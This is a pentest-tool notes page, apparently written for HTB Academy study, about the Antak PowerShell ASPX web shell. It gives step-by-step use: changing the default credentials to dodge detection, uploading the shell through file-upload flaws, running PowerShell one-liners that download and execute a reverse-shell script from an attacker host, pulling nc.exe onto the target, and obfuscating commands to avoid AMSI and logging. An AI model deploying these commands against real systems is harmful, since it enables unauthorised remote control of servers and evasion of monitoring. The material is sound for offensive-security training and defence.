# Antak

**Tags:** `#antak` `#nishang` `#webshells` `#aspx` `#powershell`

PowerShell-based ASPX web shell included in the Nishang framework. Provides an interactive PowerShell environment through the browser — supports command execution, file upload/download, and script encoding. More capable than basic command shells because it runs native PowerShell.

**Source:** https://github.com/samratashok/nishang (Antak-WebShell/)
**Install:** ships in the `nishang` package (`sudo apt install nishang` — not installed by default) → `/usr/share/nishang/Antak-WebShell/antak.aspx`

```bash
cp /usr/share/nishang/Antak-WebShell/antak.aspx .
```

> [!note]
> Requires IIS with ASP.NET and PowerShell available on the target. **Set credentials before uploading** — the shell hardcodes them near the top as `if (Username.Text == "Disclaimer" && Password.Text == "ForLegitUseOnly")`. Default is **`Disclaimer` / `ForLegitUseOnly`** (not `ForLabs` — a commonly-repeated error); change both to avoid the well-known signature.

---

## Setup

```bash
# Copy to working directory
cp /usr/share/nishang/Antak-WebShell/antak.aspx .

# Edit credentials — look for:
#   if (Username.Text == "Disclaimer" && Password.Text == "ForLegitUseOnly")
# Change both to avoid default detection

# Quick sed edit
sed -i 's/Disclaimer/myuser/; s/ForLegitUseOnly/mypassword/' antak.aspx
```

Upload via file upload vulnerability, web app file manager, or CMS plugin upload.

---

## Usage

Browse to the uploaded shell:
```
http://target/uploads/antak.aspx
```

Enter your credentials → get a PowerShell prompt in the browser.

**In the web shell interface:**
```powershell
# Whoami
whoami

# System info
systeminfo

# Network
ipconfig /all
netstat -ano

# List users
net user
net localgroup administrators

# Reverse shell from Antak back to Kali
IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.5/Invoke-PowerShellTcp.ps1')
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.5 -Port 4444

# Upload a file to target
# Use the Upload button in the web interface

# Download a file from target
(New-Object Net.WebClient).DownloadFile('http://10.10.14.5/nc.exe', 'C:\Windows\Temp\nc.exe')
```

---

## Load Nishang Reverse Shell via Antak

```powershell
# Download and execute Invoke-PowerShellTcp (on Kali: serve with python3 -m http.server)
IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.5:8000/Invoke-PowerShellTcp.ps1'); Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.5 -Port 443
```

Kali listener:
```bash
nc -lvnp 443
```

---

## OPSEC

- ASPX shells on disk — detectable by file integrity monitoring and AV
- PowerShell execution may trigger AMSI, ScriptBlock logging, and PowerShell transcription
- Encoded commands help bypass basic logging: use `-EncodedCommand` or Invoke-Obfuscation
- Remove shell after use
- Default credentials are well-known — always change before deploying

---

> [!note] **See also** — Where it fits among the other shell types: [[Class notes/HTB Academy/CPTS v2 (claude)/Shells & Payloads|Shells & Payloads]] → Web Shells. Ships inside [[Tools/Payloads & Shells/Nishang|Nishang]] (this is its `Antak-WebShell/` component); pair with [[Tools/Payloads & Shells/Nishang|Invoke-PowerShellTcp]] for a full shell. Deployment/staging workflow: [[Class notes/HTB Academy/CPTS v2 (claude)/Exploit & File Transfers|Exploit & File Transfers]]. Non-PowerShell webshell alternatives: [[Tools/Payloads & Shells/Laudanum|Laudanum]] (ASPX/PHP/JSP), [[Tools/Payloads & Shells/WhiteWinterWolf PHP Webshell|WhiteWinterWolf PHP Webshell]].

---

*Created: 2026-03-13*
*Updated: 2026-12-18*
*Model: claude-opus-5*
